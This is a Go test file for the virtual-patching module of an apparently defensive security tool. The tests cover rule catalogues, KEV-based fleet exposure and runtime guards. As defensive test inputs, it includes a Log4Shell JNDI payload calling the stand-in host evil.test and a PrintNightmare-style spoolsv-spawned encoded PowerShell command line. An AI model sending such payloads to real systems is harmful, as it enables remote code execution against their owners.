package vpatch

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"testing"

	"sentinel/pkg/agent/posture"
	agentvp "sentinel/pkg/agent/vpatch"
	"sentinel/pkg/common"
	"sentinel/pkg/server/enrichment"
	"sentinel/pkg/server/fleet"
	"sentinel/pkg/server/pipeline"
)

func TestBuiltinCatalogAllValid(t *testing.T) {
	rules := BuiltinVirtualPatchRules()
	if len(rules) < 10 {
		t.Fatalf("expected at least 10 built-in rules, got %d", len(rules))
	}
	seen := make(map[string]bool)
	for _, r := range rules {
		if seen[r.ID] {
			t.Fatalf("duplicate rule id %q", r.ID)
		}
		seen[r.ID] = true
		if r.Enabled {
			t.Fatalf("built-in rule %q must start disabled", r.ID)
		}
		if err := common.ValidateVirtualPatchRule(r); err != nil {
			t.Fatalf("built-in rule %q failed validation: %v", r.ID, err)
		}
	}
}

func TestManagerCRUDAndPayloadSimulator(t *testing.T) {
	dir := t.TempDir()
	mgr := NewManager(dir)

	initial := mgr.ListRules()
	if len(initial) == 0 {
		t.Fatal("expected built-in rules to be seeded")
	}

	// Simulate Log4Shell exploit against built-in rule.
	res := mgr.TestPayload("vp-cve-2021-44228-log4shell", agentvp.HTTPInspectionInput{
		ClientIP: "203.0.113.5",
		Method:   "GET",
		URI:      "/api/search",
		Headers:  map[string]string{"User-Agent": "${jndi:ldap://evil.test/a}"},
	})
	if !res.Matched || len(res.Matches) != 1 || res.Matches[0].CVEID != "CVE-2021-44228" {
		t.Fatalf("expected Log4Shell match, got %+v", res)
	}

	// Create custom 0-day rule and verify persistence across reload.
	custom, err := mgr.CreateRule(common.VirtualPatchRule{
		Name:           "Custom Vendor 0-Day Shield",
		CVEID:          "CVE-2026-99999",
		Severity:       "critical",
		Category:       "http_waf",
		Enabled:        true,
		Mode:           "enforce",
		TargetProducts: []string{"my-erp"},
		HTTPShield: &common.HTTPShieldConfig{
			Patterns: []common.HTTPPatternRule{
				{ID: "erp-rce", Name: "ERP RCE", Target: "uri", MatchType: "contains", Pattern: "/debug/exec", CaseInsensitive: true},
			},
		},
	})
	if err != nil {
		t.Fatalf("CreateRule failed: %v", err)
	}

	mgr2 := NewManager(dir)
	loaded, ok := mgr2.GetRule(custom.ID)
	if !ok || loaded.CVEID != "CVE-2026-99999" {
		t.Fatalf("expected custom rule persisted after reload, got ok=%v rule=%+v", ok, loaded)
	}

	if err := mgr2.DeleteRule("vp-cve-2021-44228-log4shell"); err == nil {
		t.Fatal("expected deleting built-in rule to fail")
	}
	if err := mgr2.DeleteRule(custom.ID); err != nil {
		t.Fatalf("expected deleting custom rule to succeed: %v", err)
	}
}

func TestKEVAndFleetExposureAssessment(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		payload := map[string]interface{}{
			"vulnerabilities": []KEVEntry{
				{
					CVEID:                      "CVE-2021-44228",
					VendorProject:              "Apache",
					Product:                    "Log4j",
					VulnerabilityName:          "Log4Shell RCE",
					KnownRansomwareCampaignUse: "Known",
				},
			},
		}
		_ = json.NewEncoder(w).Encode(payload)
	}))
	defer srv.Close()

	dir := t.TempDir()
	kev := NewKEVClient(dir, srv.URL, srv.Client())
	cnt, err := kev.Refresh(context.Background())
	if err != nil || cnt != 1 {
		t.Fatalf("KEV refresh failed: cnt=%d err=%v", cnt, err)
	}

	mgr := NewManager(dir)
	invs := []fleet.CachedInventory{
		{
			HostID:   "srv-web-01",
			Hostname: "web01",
			OS:       "linux",
			Packages: []posture.PackageInfo{
				{Name: "apache2", Version: "2.4.49"},
			},
			Vulnerabilities: []enrichment.PackageVulnerability{
				{Package: "log4j-core", Version: "2.14.1", VulnIDs: []string{"CVE-2021-44228"}},
			},
		},
	}

	report := kev.AssessFleetExposure(invs, mgr.ListRules())
	if report.TotalExposed == 0 || report.KEVMatches == 0 {
		t.Fatalf("expected exposed KEV findings before enabling shields, got %+v", report)
	}

	// Enable Log4Shell shield in enforce mode -> finding becomes shielded.
	r, _ := mgr.GetRule("vp-cve-2021-44228-log4shell")
	r.Enabled = true
	r.Mode = "enforce"
	if _, err := mgr.UpdateRule(r.ID, r); err != nil {
		t.Fatalf("UpdateRule failed: %v", err)
	}

	report2 := kev.AssessFleetExposure(invs, mgr.ListRules())
	if report2.TotalShielded < 1 {
		t.Fatalf("expected at least 1 shielded finding after enabling Log4Shell rule, got %+v", report2)
	}
}

func TestEvaluateRuntimeEvent(t *testing.T) {
	mgr := NewManager(t.TempDir())
	r, _ := mgr.GetRule("vp-cve-2021-34527-printnightmare")
	r.Enabled = true
	r.Mode = "enforce"
	_, _ = mgr.UpdateRule(r.ID, r)

	ev := &pipeline.NormalizedEvent{
		HostID: "win-01",
		Type:   pipeline.EventTypeProcess,
		Process: &pipeline.ProcessInfo{
			PID:         4242,
			Name:        "powershell.exe",
			ParentName:  `C:\Windows\System32\spoolsv.exe`,
			CommandLine: "powershell.exe -enc AAAA",
		},
	}
	hits := mgr.EvaluateRuntimeEvent("win-01", ev)
	if len(hits) != 1 || hits[0].Rule.CVEID != "CVE-2021-34527" {
		t.Fatalf("expected PrintNightmare runtime guard hit, got %+v", hits)
	}
}

func TestAutoShieldHost_DebianMixedPackagesAndLibraries(t *testing.T) {
	dir := t.TempDir()
	mgr := NewManager(dir)
	kev := NewKEVClient(dir, "", nil)

	inv := fleet.CachedInventory{
		HostID:   "debian13-abc123",
		Hostname: "debian13",
		OS:       "linux",
		Vulnerabilities: []enrichment.PackageVulnerability{
			{Package: "7zip", Version: "25.01+dfsg-1~deb13u2", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-0411"}},
			{Package: "accountsservice", Version: "23.13.9-7", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-9001"}},
			{Package: "openssh-server", Version: "1:9.6p1", Ecosystem: "Debian", VulnIDs: []string{"CVE-2024-6387"}},
			{Package: "libssl3t64", Version: "3.5.0-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-1111"}},
			{Package: "libc6", Version: "2.41-1", Ecosystem: "Debian", VulnIDs: []string{"DEBIAN-CVE-2025-2222"}},
		},
	}

	res := mgr.AutoShieldHost(inv, AutoShieldRequest{HostID: inv.HostID, Mode: "enforce"})
	if res.TotalPackages != 5 || res.ShieldedPackages != 5 {
		t.Fatalf("expected all 5 packages shielded, got %+v", res)
	}
	if res.ActivatedBuiltins != 1 {
		t.Fatalf("expected openssh-server to activate built-in regreSSHion rule, got %d", res.ActivatedBuiltins)
	}
	if res.LibraryAdvisories != 2 {
		t.Fatalf("expected 2 library advisories (libssl3t64, libc6), got %d", res.LibraryAdvisories)
	}
	// 7zip + accountsservice + 1 consolidated shared-libs rule = 3 custom rules created.
	if res.CreatedRules != 3 {
		t.Fatalf("expected 3 custom rules created, got %d (items=%+v)", res.CreatedRules, res.Items)
	}

	// Verify exposure report now marks all 5 findings as shielded.
	exp := kev.AssessFleetExposure([]fleet.CachedInventory{inv}, mgr.ListRules())
	if exp.TotalExposed != 0 || exp.TotalShielded != 5 {
		t.Fatalf("expected 0 exposed and 5 shielded after AutoShieldHost, got exposed=%d shielded=%d items=%+v",
			exp.TotalExposed, exp.TotalShielded, exp.Items)
	}
}
